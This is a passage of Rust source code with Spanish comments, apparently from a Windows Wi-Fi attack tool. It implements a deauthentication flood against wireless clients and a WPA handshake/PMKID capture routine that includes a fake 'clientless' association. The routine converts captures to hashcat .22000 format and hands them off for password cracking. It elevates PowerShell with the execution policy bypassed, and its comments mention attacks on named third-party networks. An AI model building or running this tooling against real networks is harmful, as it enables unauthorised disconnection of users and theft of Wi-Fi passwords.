        } else {
            format!("✅ RT3070 en CH{} (pedido {requested}), coincide con el monitor. Listo para TX.", actual.unwrap_or(requested))
        };
        TxPreflightResult { ok, requested, actual, monitor_channel, message }
    }).await.unwrap_or_else(|_| TxPreflightResult {
        ok: false, requested: channel, actual: None, monitor_channel, message: "join error".into()
    })
}

// ── E0-32: deauth AIC8800D80 por WinUSB con rebind reversible (no RT3070) ──

/// Validacion honesta de MAC. Sin hardcode.
fn is_mac(s: &str) -> bool {
    let b = s.trim();
    b.len() == 17 && b.chars().enumerate().all(|(i, c)| if i % 3 == 2 { c == ':' } else { c.is_ascii_hexdigit() })
}

#[derive(Serialize)]
pub struct AicDeauthResult {
    pub success: bool,
    pub message: String,
    pub output: String,
    pub assoc: u32,
    pub auth: u32,
    pub max_gap_ms: u64,
    pub frames_sent: u32,
    pub restored_vendor: bool,
}

fn parse_aic_kick(out: &str, key: &str) -> Option<u64> {
    for tok in out.split(|c: char| c.is_whitespace()) {
        if let Some(rest) = tok.strip_prefix(key) {
            if let Ok(v) = rest.trim_matches(',').parse::<u64>() { return Some(v); }
        }
    }
    None
}

/// Desautentica un cliente propio en 5/2,4 GHz con el AIC8800D80 por USB crudo
/// WinUSB (`aic_fw.exe aic_kick_flood`). Rebind WinUSB reversible auto-elevado
/// (UAC) via `aic_deauth.ps1`; restaura siempre vendor `aicusbwifi/oem410.inf`.
/// Efecto REAL = `assoc`/`auth` observados; nunca simula. NO `FIRMWARE(8)`.
/// Log + resultado en `C:\Users\Public\aic_deauth_app.*`.
#[command]
pub async fn aic_deauth(
    bssid: String,
    freq: u16,
    client: String,
    flood_secs: Option<u32>,
    reason: Option<u16>,
    tail_secs: Option<u32>,
) -> AicDeauthResult {
    let fail = |msg: String| AicDeauthResult {
        success: false, message: msg, output: String::new(),
        assoc: 0, auth: 0, max_gap_ms: 0, frames_sent: 0, restored_vendor: false,
    };

    let bssid = bssid.trim().to_lowercase();
    let client = client.trim().to_lowercase();
    if !is_mac(&bssid) { return fail("❌ BSSID inválido".into()); }
    if !is_mac(&client) { return fail("❌ Cliente inválido".into()); }
    let flood_secs = flood_secs.unwrap_or(10).clamp(1, 60);
    let reason = reason.unwrap_or(1);
    let tail_secs = tail_secs.unwrap_or(10).clamp(0, 60);

    // Resolver rutas sin hardcode.
    let root = match usb_tx_root() {
        Some(d) => d,
        None => return fail("❌ Binarios usb_tx no encontrados (aic_fw.exe). Compila driver_re/usb_tx.".into()),
    };
    let exe = match usb_tx_exe("aic_fw.exe") { Ok(e) => e, Err(e) => return fail(e) };
    let script = [
        root.join("aic_deauth.ps1"),
        root.join("..").join("driver_re").join("usb_tx").join("aic_deauth.ps1"),
    ].into_iter().find(|p| p.exists())
      .or_else(|| std::env::var("CARGO_MANIFEST_DIR").ok().and_then(|m|
            std::path::Path::new(&m).parent().map(|w| w.join("driver_re").join("usb_tx").join("aic_deauth.ps1")))
          .filter(|p| p.exists()))
      .map(|p| p.to_string_lossy().into_owned())
      .unwrap_or_else(|| root.join("aic_deauth.ps1").to_string_lossy().into_owned());
    if !std::path::Path::new(&script).exists() {
        return fail(format!("❌ aic_deauth.ps1 no encontrado (buscado en {})", root.display()));
    }
    // Paquete WinUSB para AIC (firmado). Fallback vacío -> el script usa su ruta por defecto.
    let usb_inf = {
        let cands = [
            root.join("aic_winusb_pkg").join("aic8800_winusb.inf"),
            root.join("aic8800_winusb.inf"),
        ];
        cands.iter().find(|p| p.exists()).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default()
    };

    let log = "C:\\Users\\Public\\aic_deauth_app.log";
    let result_file = "C:\\Users\\Public\\aic_deauth_app.result";

    // PowerShell no-elevado que re-eleva el script (un solo UAC) y espera.
    let q = |s: &str| s.replace('\'', "''");
    let inner = format!(
        "& '{}' -Bssid '{}' -Freq {} -Client '{}' -FloodSecs {} -Reason {} -TailSecs {} \
         -Exe '{}' -UsbInf '{}' -LogPath '{}' -ResultPath '{}'",
        q(&script), q(&bssid), freq, q(&client), flood_secs, reason, tail_secs,
        q(&exe), q(&usb_inf), q(log), q(result_file),
    );

    // Un solo rebind WinUSB a la vez (B4 revisión 2026-12-07): deauth y captura
    // comparten el mismo device; sin este candado dos sesiones se pisan.
    // El borrado de result/.out/.code va DENTRO del lock (antes había ventana
    // de carrera entre sesiones concurrentes; revisión 2026-12-10).
    let _guard = aic_lock().lock().await;
    let _ = std::fs::remove_file(result_file);
    let _ = std::fs::remove_file(format!("{result_file}.out"));
    let _ = std::fs::remove_file(format!("{result_file}.code"));
    let spawn = tauri::async_runtime::spawn_blocking(move || {
        crate::process_util::hidden_command("powershell.exe")
            .args(["-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", &inner])
            .output()
    }).await;

    let _output = match spawn { Ok(Ok(o)) => o, Ok(Err(e)) => return fail(format!("❌ No se pudo lanzar elevación (UAC): {e}")), Err(_) => return fail("join error".into()) };
    // Leer resultado honesto del log/resultado escrito por el script elevado.
    let result_code = read_result_text(result_file)
        .and_then(|s| s.strip_prefix("result=").map(|v| v.to_string()))
        .and_then(|v| v.parse::<i32>().ok());
    let output = std::fs::read_to_string(format!("{result_file}.out")).unwrap_or_default();
    let log_text = std::fs::read_to_string(log).unwrap_or_default();
    let combined = if output.is_empty() { log_text.clone() } else { format!("{output}\n--- log ---\n{log_text}") };

    let assoc = parse_aic_kick(&combined, "assoc=").unwrap_or(0) as u32;
    let auth = parse_aic_kick(&combined, "auth=").unwrap_or(0) as u32;
    let max_gap_ms = parse_aic_kick(&combined, "max_gap_ms=").unwrap_or(0);
    let frames_sent = parse_aic_kick(&combined, "sent=").unwrap_or(0) as u32;
    let mut restored_vendor = log_text.contains("Vendor restored:");
    let result_code = match result_code { Some(c) => c, None => return fail(format!("❌ El script elevado no produjo resultado (¿UAC cancelado?). Log: {log}\n{combined}")) };
    // 1.0.110: result=2 → un reintento de restore (fleco de la revisión
    // 1.0.109: este comando no lo tenía y la antena quedaba en WinUSB).
    let mut recovered = false;
    if !restored_vendor && result_code == 2 && retry_vendor_restore_once().await {
        restored_vendor = true;
        recovered = true;
    }

    let effect = assoc > 0 || auth > 0;
    let message = if result_code == 2 && recovered {
        format!("⚠️ acción ejecutada; el vendor no se restauró a la primera (result=2) pero sí en el reintento automático. Log {log}")
    } else if result_code == 2 {
        format!("⚠️ acción ejecutada pero vendor NO restaurado (CRITICAL). Verifica con usb_raw_restore. Log {log}")
    } else if result_code != 0 {
        format!("❌ deauth no completado (result={result_code}). Log {log}")
    } else if effect {
        format!("✅ Deauth al aire confirmado: assoc={assoc} auth={auth} max_gap_ms={max_gap_ms} sent={frames_sent}. Driver restaurado.")
    } else {
        format!("⚠️ TX enviado (sent={frames_sent}) pero sin re-asociación observada (assoc=0 auth=0 max_gap_ms={max_gap_ms}). No se simula efecto. Log {log}")
    };

    AicDeauthResult {
        success: (result_code == 0 || recovered) && effect,
        message,
        output: combined,
        assoc, auth, max_gap_ms, frames_sent, restored_vendor,
    }
}

// ── D-13 / E0-33: aic_handshake — EAPOL + .22000 en un paso (AIC sola) ──────
// El crack NO se hace aquí: lo ejecuta el plan dirigido (`crack_plan_run_bg`)
// desde la UI. Antes se lanzaba un `rockyou` suelto (sin reglas ni máscaras)
// que además no dejaba rastro de etapas agotadas (medido 2026-12-05).
#[derive(Serialize)]
pub struct AicHandshakeResult {
    pub success: bool,
    pub message: String,
    pub pcap: String,
    pub hash22000: String,
    pub cracked: String,
    pub output: String,
    /// true = hay .22000 con hash(es) válidos y el crack queda para el plan.
    pub crack_delegated: bool,
    /// Nº real de líneas WPA*01/WPA*02 escritas.
    pub hash_count: usize,
}

// Firma del comando Tauri: los nombres de los parámetros son el contrato con
// `invoke('aic_handshake', {...})` en src/app.js; agruparlos rompería el cableado.
#[allow(clippy::too_many_arguments)]
#[command]
pub async fn aic_handshake(
    bssid: String,
    freq: u16,
    ssid: String,
    client: Option<String>,
    count: Option<u32>,
    scan_secs: Option<u64>,
    observe_secs: Option<u64>,
    alt_bssid: Option<String>,
    alt_freq: Option<u16>,
    force_fresh: Option<bool>,
) -> AicHandshakeResult {
    let fail = |msg: String| AicHandshakeResult {
        success: false, message: msg, pcap: String::new(), hash22000: String::new(),
        cracked: String::new(), output: String::new(), crack_delegated: false, hash_count: 0,
    };
    let bssid = bssid.trim().to_lowercase();
    if !is_mac(&bssid) { return fail("❌ BSSID inválido".into()); }
    if ssid.trim().is_empty() { return fail("❌ SSID requerido para el .22000".into()); }
    let count = count.unwrap_or(8).clamp(1, 30);
    let scan_secs = scan_secs.unwrap_or(10).clamp(1, 60);
    let observe_secs = observe_secs.unwrap_or(15).clamp(1, 60);
    let client = client.unwrap_or_default().trim().to_lowercase();

    let root = match usb_tx_root() { Some(d) => d, None => return fail("❌ Binarios usb_tx no encontrados.".into()) };
    let exe = match usb_tx_exe("aic_fw.exe") { Ok(e) => e, Err(e) => return fail(e) };
    let script = [root.join("aic_deauth.ps1"), root.join("..").join("driver_re").join("usb_tx").join("aic_deauth.ps1")]
        .into_iter().find(|p| p.exists())
        .or_else(|| std::env::var("CARGO_MANIFEST_DIR").ok().and_then(|m|
            std::path::Path::new(&m).parent().map(|w| w.join("driver_re").join("usb_tx").join("aic_deauth.ps1")))
            .filter(|p| p.exists()))
        .map(|p| p.to_string_lossy().into_owned())
        .unwrap_or_else(|| root.join("aic_deauth.ps1").to_string_lossy().into_owned());
    if !std::path::Path::new(&script).exists() { return fail("❌ aic_deauth.ps1 no encontrado.".into()); }
    let usb_inf = [root.join("aic_winusb_pkg").join("aic8800_winusb.inf"), root.join("aic8800_winusb.inf")]
        .iter().find(|p| p.exists()).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default();

    // Sin hardcode (B2 revisión 2026-12-07): %TEMP% del usuario real, no una
    // ruta de otro perfil de Windows.
    let dir = std::env::temp_dir().join("uifipill");
    let _ = std::fs::create_dir_all(&dir);
    let pcap = dir.join("aic_handshake.pcap").to_string_lossy().into_owned();
    let hash22000 = format!("{pcap}.22000");
    // Banda alternativa del mismo SSID (cliente dual-band). Mismo UAC: el
    // script solo la intenta si la banda elegida no capturo EAPOL.
    let alt_pcap = dir.join("aic_handshake_alt.pcap").to_string_lossy().into_owned();
    let alt_hash = format!("{alt_pcap}.22000");
    let alt = alt_bssid.map(|s| s.trim().to_lowercase())
        .filter(|s| is_mac(s) && s != &bssid)
        .and_then(|s| alt_freq.filter(|f| *f >= 2400).map(|f| (s, f)));
    let log = "C:\\Users\\Public\\aic_handshake.log";
    let result_file = "C:\\Users\\Public\\aic_handshake.result";
    let meta_file = "C:\\Users\\Public\\aic_handshake.meta";
    let (pcap_m, hash_m) = (pcap.clone(), hash22000.clone());
    // Serializa las capturas AIC: el cazador automático y el ataque manual
    // pueden pedirla a la vez y dos rebinds WinUSB simultáneos se pisan (medido:
    // uno restaura el vendor mientras el otro abre el chip -> "pcap no generado").
    let _guard = aic_lock().lock().await;
    let meta = format!("bssid={bssid}\nfreq={freq}\n");
    // Comprobar la caché y guardar el hash ANTES de borrar la marca de objetivo.
    let alt_key = alt.as_ref().map(|(b, _)| b.as_str()).unwrap_or("");
    let (reuse, prev_valid) = aic_cache_state(
        meta_file, &pcap_m, &hash22000, &meta, &bssid, alt_key, &ssid);
    // forceFresh (cazador automático): un intento nuevo SIEMPRE captura de
    // verdad. Sin esto, tras una captura fallida el .22000 anterior restaurado
    // + el pcap fresco hacían \"reutilizar\" la captura fallida una y otra vez
    // (intentos instantáneos idénticos, medido 2026-12-10).
    if reuse && !force_fresh.unwrap_or(false) {
        let out = std::fs::read_to_string(log).unwrap_or_default();
        let mut r = finish(&pcap_m, &hash_m, ssid.as_str(), out, alt_pcap, alt_hash, prev_valid).await;
        r.message = format!("♻️ Captura reutilizada (mismo objetivo, <90 s y con material válido; no se re-capturó). {}", r.message);
        if r.hash_count > 0 {
            if let Some(ap) = archive_material(&dir, &bssid, &r.pcap, &r.hash22000) {
                r.message = format!("{} Archivo por BSSID: {}", r.message, ap);
            }
        }
        return r;
    }

    let _ = std::fs::remove_file(result_file);
    let _ = std::fs::remove_file(format!("{result_file}.out"));
    let _ = std::fs::remove_file(format!("{result_file}.alt.out"));
    let _ = std::fs::remove_file(format!("{result_file}.code"));
    let _ = std::fs::remove_file(meta_file);

    let _ = std::fs::remove_file(&pcap);
    let _ = std::fs::remove_file(&hash22000);
    let _ = std::fs::remove_file(&alt_pcap);
    let _ = std::fs::remove_file(&alt_hash);
    let _ = std::fs::write(meta_file, meta);

    // SSID en hex para la vía clientless (auth+assoc -> M1/PMKID).
    let ssid_hex: String = ssid.as_bytes().iter().map(|b| format!("{b:02x}")).collect();
    let q = |s: &str| s.replace('\'', "''");
    let (alt_b, alt_f) = alt.clone().unwrap_or((String::new(), 0));
    let inner = format!(
        "& '{}' -Mode capture -Bssid '{}' -Freq {} -Client '{}' -Count {} -FloodSecs {} -TailSecs {} \
         -Pcap '{}' -SsidHex '{}' -AltBssid '{}' -AltFreq {} -AltPcap '{}' \
         -Exe '{}' -UsbInf '{}' -LogPath '{}' -ResultPath '{}'",
        q(&script), q(&bssid), freq, q(&client), count, scan_secs, observe_secs,
        q(&pcap), q(&ssid_hex), q(&alt_b), alt_f, q(&alt_pcap),
        q(&exe), q(&usb_inf), q(log), q(result_file),
    );
    let spawn = tauri::async_runtime::spawn_blocking(move || {
        crate::process_util::hidden_command("powershell.exe")
            .args(["-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", &inner]).output()
    }).await;
    let _ = match spawn { Ok(Ok(o)) => o, Ok(Err(e)) => return fail(format!("❌ No se pudo lanzar elevación (UAC): {e}")), Err(_) => return fail("join error".into()) };
    let log_text = std::fs::read_to_string(log).unwrap_or_default();
    // Un pcap con SOLO la cabecera (24 bytes) no tiene ni un paquete: NO es una
    // captura. `.exists()` no basta (medido: ap_frames=0, pcap=24B, result=0).
    let pcap_len = std::fs::metadata(&pcap).map(|m| m.len()).unwrap_or(0);
    if !std::path::Path::new(&pcap).exists() || pcap_len <= 24 {
        let res = read_result_text(result_file).unwrap_or_default();
        let code = read_result_text(&format!("{result_file}.code")).unwrap_or_default();
        let tail: Vec<String> = std::fs::read_to_string(format!("{result_file}.out")).unwrap_or_default()
            .lines().rev().take(12).map(|s| s.to_string()).collect();
        let keep = restore_prev_22000(&hash22000, &prev_valid);
        return fail(format!("❌ pcap vacío ({pcap_len} B, sin paquetes) (result='{}' code='{}'). Últimas líneas:\n{}\nLog: {log}\n{log_text}{keep}",
            res.trim(), code.trim(), tail.into_iter().rev().collect::<Vec<_>>().join("\n")));
    }
    let result_code = read_result_text(result_file)
        .and_then(|s| s.strip_prefix("result=").map(|v| v.trim().to_string()))
        .and_then(|v| v.parse::<i32>().ok())
        .or_else(|| result_code_from_log(&log_text));
    let mut out = finish(&pcap, &hash22000, ssid.as_str(), log_text, alt_pcap, alt_hash, prev_valid).await;
    if result_code == Some(2) {
        // 1.0.109: un reintento de restore antes de declarar la antena muerta.
        if retry_vendor_restore_once().await {
            out.message = format!("⚠️ La captura terminó con result=2 (vendor no restaurado a la primera) pero SÍ en el reintento automático: la antena vuelve a ser WiFi. {}", out.message);
        } else {
            out.success = false;
            out.message = format!("⚠️ La captura terminó pero el driver vendor NO se restauró (result=2, CRITICAL): la antena sigue en WinUSB. Usa «Restaurar antena». {}", out.message);
        }
    } else if result_code != Some(0) {
        out.success = false;
        out.message = format!("⚠️ Captura con avisos (result={result_code:?}). {}", out.message);
    }
    // 1.0.108: archivar por BSSID (la ruta principal compartida la pisa la
    // siguiente captura de OTRO AP; el material de este queda a salvo).
    if out.hash_count > 0 {
        if let Some(ap) = archive_material(&dir, &bssid, &out.pcap, &out.hash22000) {
            out.message = format!("{} Archivo por BSSID: {}", out.message, ap);
        }
    }
    out
}

fn aic_capture_fresh(pcap: &str) -> bool {
    std::fs::metadata(pcap).ok().is_some_and(|t| {
        t.len() > 24 && t.modified().ok()
            .and_then(|m| m.elapsed().ok()).is_some_and(|d| d.as_secs() < 90)
    })
}

/// Lee un fichero de resultado del script quitando el BOM UTF-8 y espacios.
/// PowerShell 5.1 (`Set-Content -Encoding utf8`) escribe BOM (EF BB BF): sin
/// quitarlo, `strip_prefix("result=")` fallaba y TODA captura se reportaba como
/// `result=None` (medido 2026-12-09), ocultando también `result=2`.
/// ¿La línea del `.cracked` (`<hash22000>:<password>`) corresponde a una
/// línea del `.22000` indicado? El hash WPA*01/02 no contiene ':'.
fn cracked_line_matches(hash22000: &str, cracked_line: &str) -> bool {
    let hash_part = cracked_line.split(':').next().unwrap_or("").trim();
    std::fs::read_to_string(hash22000)
        .map(|t| t.lines().any(|l| l.trim() == hash_part))
        .unwrap_or(false)
}

/// Busca una línea matching en TODAS las líneas no vacías de `.cracked`, no
/// solo la primera (F11 cont.88). `.cracked` puede contener entradas viejas +
/// la clave válida actual; se conserva la válida y se descartan las antiguas.
fn find_matching_cracked_line(hash22000: &str, cracked_path: &str) -> Option<String> {
    let cracked = std::fs::read_to_string(cracked_path).ok()?;
    cracked.lines()
        .map(str::trim)
        .find(|l| !l.is_empty() && cracked_line_matches(hash22000, l))
        .map(|s| s.to_string())
}

fn read_result_text(path: &str) -> Option<String> {
    std::fs::read_to_string(path).ok()
        .map(|s| s.trim_start_matches('\u{feff}').trim().to_string())
}

/// Fallback cuando el `.result` no se puede leer: el script loguea
/// `=== END result=N ===` al terminar (si ese log existe, el script terminó).
/// Evita el engañoso `result=None` en capturas que sí finalizaron bien.
fn result_code_from_log(log_text: &str) -> Option<i32> {
    let tail = log_text.rsplit("END result=").next()?;
    if tail == log_text { return None; }
    let digits: String = tail.chars().skip_while(|c| *c == ' ').take_while(|c| c.is_ascii_digit() || *c == '-').collect();
    digits.parse::<i32>().ok()
}

/// ¿El `.22000` contiene material del objetivo? Una línea WPA*01/WPA*02
/// cuenta si su `MAC_AP` es el BSSID pedido, el de su banda alternativa, o si
/// su ESSID coincide con el SSID del objetivo (banda gemela del mismo equipo).
/// Motivo (medido 2026-12-12): al atacar MIWIFI_APUM se reutilizó el PMKID de
/// sagemcomDEF0 desde la ruta compartida. El `meta` puede ser del objetivo
/// nuevo aunque el fichero contenga material de otra red restaurado por una
/// captura vacía anterior; hay que mirar el CONTENIDO, no solo el meta.
fn material_matches_target(text: &str, bssid: &str, alt_bssid: &str, ssid: &str) -> bool {
    // Los MAC del .22000 van SIN separadores (`44d454bcdef6`) mientras la UI y
    // el script usan `44:d4:54:bc:de:f6`: comparar en hex puro (medido).
    fn mac_key(s: &str) -> String {
        s.chars().filter(|c| c.is_ascii_hexdigit())
            .map(|c| c.to_ascii_lowercase()).collect()
    }
    let bssid = mac_key(bssid);
    let alt = mac_key(alt_bssid);
    let ssid = ssid.trim();
    let ssid_hex: String = ssid.as_bytes().iter().map(|b| format!("{b:02x}")).collect();
    text.lines().filter_map(|l| {
        let t = l.trim();
        (t.starts_with("WPA*01*") || t.starts_with("WPA*02*")).then_some(t)
    }).any(|line| {
        let parts: Vec<&str> = line.split('*').collect();
        let ap = parts.get(3).map(|s| mac_key(s)).unwrap_or_default();
        let essid = parts.get(5).map(|s| s.to_ascii_lowercase()).unwrap_or_default();
        (!bssid.is_empty() && ap == bssid)
            || (!alt.is_empty() && ap == alt)
            || (!ssid.is_empty() && (essid == ssid_hex || essid == ssid.to_ascii_lowercase()))
    })
}

fn aic_cache_state(meta_file: &str, pcap: &str, hash: &str, expected_meta: &str,
                   bssid: &str, alt_bssid: &str, ssid: &str) -> (bool, Option<String>) {
    let same_target = std::fs::read_to_string(meta_file).ok().as_deref() == Some(expected_meta);
    if !same_target { return (false, None); }
    // Solo se reutiliza una captura que YA produjo material crackeable. Reusar
    // una captura fallida hacía que el cazador "intentara" N veces sin capturar
    // (medido 2026-12-09: intentos #1–#4 idénticos, mismo pcap). Además, desde
    // 1.0.118 el material debe pertenecer al objetivo (no basta el meta).
    let prev = read_prev_22000(hash)
        .filter(|text| material_matches_target(text, bssid, alt_bssid, ssid));
    (prev.is_some() && aic_capture_fresh(pcap), prev)
}

fn hlog_get(log: &str, key: &str) -> u32 {
    let mut v = 0u32;
    for tok in log.split(|c: char| c.is_whitespace()) {
        if let Some(rest) = tok.strip_prefix(key) {
            if let Some(n) = rest.strip_prefix('=').and_then(|s| s.parse::<u32>().ok()).or_else(|| rest.parse().ok()) {
                v = n;
            }
        }
    }
    v
}

/// Valor textual de una clave `clave=valor` en el log (p. ej. `client=<MAC>`
/// de `AIC_DEAUTH_CLIENT_RESULT`). Gana la última aparición (la línea RESULT).
fn hlog_str(log: &str, key: &str) -> Option<String> {
    let mut v = None;
    for tok in log.split(|c: char| c.is_whitespace()) {
        if let Some(rest) = tok.strip_prefix(key) {
            let rest = rest.strip_prefix('=').unwrap_or(rest);
            if !rest.is_empty() { v = Some(rest.to_string()); }
        }
    }
    v
}

/// Cuenta líneas con material crackeable real (WPA*01 PMKID / WPA*02 EAPOL).
fn count_wpa_lines(text: &str) -> usize {
    text.lines().filter(|l| {
        let t = l.trim_start();
        t.starts_with("WPA*01*") || t.starts_with("WPA*02*")
    }).count()
}

/// `.22000` válido que ya había en disco ANTES de sobrescribirlo con una
/// captura nueva (se lee antes de llamar al conversor).
fn read_prev_22000(path: &str) -> Option<String> {
    let prev = std::fs::read_to_string(path).ok()?;
    if count_wpa_lines(&prev) > 0 { Some(prev) } else { None }
}

/// Si la captura no produjo nada crackeable, restaura el `.22000` anterior y
/// devuelve una nota para el mensaje (nunca se deja un fichero vacío pisando
/// material bueno).
fn restore_prev_22000(path: &str, prev: &Option<String>) -> String {
    match prev {
        Some(p) => {
            let _ = std::fs::write(path, p);
            " Se conserva el .22000 anterior (no se pisa con uno vacío).".to_string()
        }
        None => String::new(),
    }
}

/// Motivo real de una captura sin material, a partir del log de `aic_fw`:
/// sin clientes del AP no hay M2; si la asociación clientless se rechaza,
/// tampoco hay M1/PMKID. Antes quedaba solo en el `.out` (la UI decía
/// "pcap sin hash" sin explicar nada).
fn aic_capture_diagnostics(log_text: &str) -> String {
    if !log_text.contains("AIC_DEAUTH_CLIENT") { return String::new(); }
    let mut diag = String::new();
    if log_text.contains("candidates=") && hlog_get(log_text, "candidates=") == 0 {
        diag += "No se detectó ningún cliente de este AP en la ventana de escaneo (candidates=0): sin cliente real no puede haber M2/M4; solo un PMKID en M1 serviría. ";
    }
    if log_text.contains("clientless_result") && log_text.contains("assoc=") && hlog_get(log_text, "assoc=") == 0 {
        diag += "La asociación falsa (clientless) fue rechazada por el AP (assoc=0): sin M1/PMKID. ";
    }
    if log_text.contains("using forced client") {
        diag += "Se usó el cliente forzado indicado; si no estaba asociado, no habrá M2. ";
    }
    // Deauth sin efecto (medido 2026-12-10, cliente 50:31:23:27:f8:dd): se
    // enviaron deauths/flood pero el cliente nunca se re-asoció ni soltó M2.
    if log_text.contains("AIC_DEAUTH_CLIENT_RESULT")
        && hlog_get(log_text, "sent=") > 0
        && hlog_get(log_text, "reassoc=") == 0
        && hlog_get(log_text, "m2_client=") == 0 {
        diag += "Deauth enviado sin efecto observado (reassoc=0): el cliente no se desconectó (posible PMF del cliente, protección 802.11w, fuera de alcance RF o SA sustituida por el firmware); sin reconexión no hay M2 nuevo. ";
        // 1.0.105: aflorar la evidencia del log (cliente/candidates/flood)
        // en vez de solo hipótesis genéricas (medido 2026-12-10 23:xx: MIWIFI
        // y Livebox repetían este mensaje sin decir contra quién ni si hubo flood).
        let client = hlog_str(log_text, "client=").unwrap_or_else(|| "?".to_string());
        let candidates = if log_text.contains("candidates=") {
            hlog_get(log_text, "candidates=").to_string()
        } else { "?".to_string() };
        diag += &format!("Detalle del intento: cliente={client} candidates={candidates} flood={}. ", hlog_get(log_text, "flood="));
    }
    // 1.0.105: PMF obligatorio confirmado sale del RSN del propio AP
    // (`mfpr=true` en la línea rsn_caps / aviso MFPR=1 de aic_fw), no es hipótesis.
    if log_text.contains("mfpr=true") || log_text.contains("MFPR=1") {
        diag += "PMF obligatorio confirmado en el RSN (MFPR=1): el deauth sin protección se ignora; el 4-way no se puede forzar por deauth. ";
    }
    diag
}

// Convierte el/los pcap a .22000 y los fusiona. NO lanza hashcat (E0-33): el
// crack lo hace el plan dirigido. Veredicto honesto: hash listo, EAPOL parcial
// o pcap sin material.
/// 1.0.108: archiva el material de una captura junto a su BSSID
/// (`<dir>/archive/<bssid>.22000` + `.pcap`) para que la siguiente captura
/// de OTRO AP no pise el hash de este (la ruta principal es compartida y
/// efímera en TEMP). Devuelve la ruta archivada del `.22000`, si la hubo.
fn archive_material(dir: &std::path::Path, bssid: &str, pcap: &str, hash22000: &str) -> Option<String> {
    let stem: String = bssid.trim().to_lowercase().chars()
        .map(|c| if c == ':' { '-' } else { c })
        .filter(|c| c.is_ascii_alphanumeric() || *c == '-')
        .collect();
    let stem = if stem.is_empty() { "unknown".to_string() } else { stem };
    let text = std::fs::read_to_string(hash22000).ok()?;
    if count_wpa_lines(&text) == 0 { return None; }
    let adir = dir.join("archive");
    std::fs::create_dir_all(&adir).ok()?;
    let apath = adir.join(format!("{stem}.22000"));
    std::fs::copy(hash22000, &apath).ok()?;
    let plen = std::fs::metadata(pcap).map(|m| m.len()).unwrap_or(0);
    if plen > 24 {
        let _ = std::fs::copy(pcap, adir.join(format!("{stem}.pcap")));
    }
    Some(apath.to_string_lossy().into_owned())
}

async fn finish(
    pcap: &str,
    hash22000: &str,
    ssid: &str,
    log_text: String,
    alt_pcap: String,
    alt_hash: String,
    prev_valid: Option<String>,
) -> AicHandshakeResult {
    // Material honesto: SOLO líneas WPA*01/WPA*02 cuentan como hash crackeable
    // (no cualquier línea no vacía). Y NUNCA se pisa un `.22000` válido previo
    // con uno vacío: una captura fallida no destruye el material que ya tenías.
    // El llamador ya lo leyó antes de borrar el hash y lanzar la captura.
    let conv = crate::pcap_convert::convert_pcap_to_22000_with_ssid(
        pcap.to_string(), hash22000.to_string(), Some(ssid)).await;

    // Fusionar la banda alternativa si el script llego a intentarla.
    let mut alt_msg = String::new();
    let mut alt_partial = 0usize;
    if std::path::Path::new(&alt_pcap).exists() {
        let conv2 = crate::pcap_convert::convert_pcap_to_22000_with_ssid(
            alt_pcap.clone(), alt_hash.clone(), Some(ssid)).await;
        alt_partial = conv2.handshake_count;
        let mut lines: Vec<String> = std::fs::read_to_string(hash22000).unwrap_or_default()
            .lines().filter(|l| !l.trim().is_empty()).map(|s| s.to_string()).collect();
        for l in std::fs::read_to_string(&alt_hash).unwrap_or_default().lines() {
            if !l.trim().is_empty() && !lines.iter().any(|x| x == l) { lines.push(l.to_string()); }
        }
        let _ = std::fs::write(hash22000, lines.join("\n"));
        alt_msg = format!(" Banda alternativa {}: {}.", alt_pcap, conv2.messages.join("; "));
    }
    let total = count_wpa_lines(&std::fs::read_to_string(hash22000).unwrap_or_default());
    let cracked_path = format!("{hash22000}.cracked");

    if total == 0 {
        // Distinguir "no hay nada" de "hay EAPOL parcial": un EAPOL suelto
        // (M1 o M3 sin pareja) no es crackeable y antes se reportaba como si
        // el pcap estuviera vacio. Los contadores vienen del log REAL de aic_fw.
        let m1 = hlog_get(&log_text, "m1="); let m2 = hlog_get(&log_text, "m2=");
        let m3 = hlog_get(&log_text, "m3="); let eapol = hlog_get(&log_text, "eapol=");
        // M2 del CLIENTE objetivo (m2_client=), no el global (puede ser de otro STA).
        let m2c = hlog_get(&log_text, "m2_client=");
        let partial_n = conv.handshake_count + alt_partial;
        let partial = if partial_n > 0 || m1 > 0 || m2 > 0 || m3 > 0 {
            let n = if eapol > 0 { eapol } else { partial_n as u32 };
            let clientless = log_text.contains("clientless_result") || log_text.contains("clientless:");
            let mut notes = String::new();
            if log_text.contains("akm_sae=1") {
                notes += "El AP anuncia SAE (WPA3): si el cliente elige SAE no habrá M1/M2 PSK. ";
            }
            if log_text.contains("MFPR=1") {
                notes += "PMF obligatorio: el deauth sin protección se ignora. ";
            }
            if m1 > 0 && (m2c == 0) {
                if clientless {
                    format!("Se intentó SIN CLIENTE REAL (clientless): {n} EAPOL (m1={m1}, M2=0). M1 sin M2 es lo esperado (no conocemos la PSK): solo serviría un PMKID incluido en M1 y el AP no lo envió. {notes}")
                } else {
                    format!("Se vieron {n} EAPOL (m1={m1}, m2={m2}, m2_cliente={m2c}, m3={m3}) sin M2 del cliente ni PMKID en M1: no es crackeable. Causas posibles: cliente dormido/en otra banda, su M2 no se recibe, o el AP no expone PMKID. {notes}")
                }
            } else if m2 > 0 {
                format!("Se vieron {n} EAPOL (m1={m1}, m2={m2}, m2_cliente={m2c}, m3={m3}) pero no se pudo construir el .22000 (falta ANonce/ESSID o el EAPOL no es válido). {notes}")
            } else {
                format!("Se vieron {n} EAPOL sin pareja M1+M2 utilizable (m1={m1}, m2={m2}, m3={m3}). {notes}")
            }
        } else {
            String::new()
        };
        // Diagnóstico del scan real de aic_fw: sin clientes del AP no hay M2
        // posible, y si el AP rechaza la asociación falsa tampoco hay M1/PMKID.
        // Antes esto quedaba solo en el .out y la UI decía "pcap sin hash".
        let diag = aic_capture_diagnostics(&log_text);
        let keep = restore_prev_22000(hash22000, &prev_valid);
        // F18 cont.88: captura nueva sin material + `.22000` previo restaurado +
        // `.cracked` matching (en cualquier línea no vacía) = ya crackeado,
        // no `total==0` falso. `.cracked` obsoleto se elimina si no hay matching.
        if let Some(line) = find_matching_cracked_line(hash22000, &cracked_path) {
            let restored_total = count_wpa_lines(&std::fs::read_to_string(hash22000).unwrap_or_default());
            return AicHandshakeResult { success: true,
                message: format!("✅ Handshake ya crackeado antes (captura nueva sin material; .22000 previo restaurado): {line}{keep}"),
                pcap: pcap.to_string(), hash22000: hash22000.to_string(), cracked: line,
                output: log_text, crack_delegated: true, hash_count: restored_total };
        }
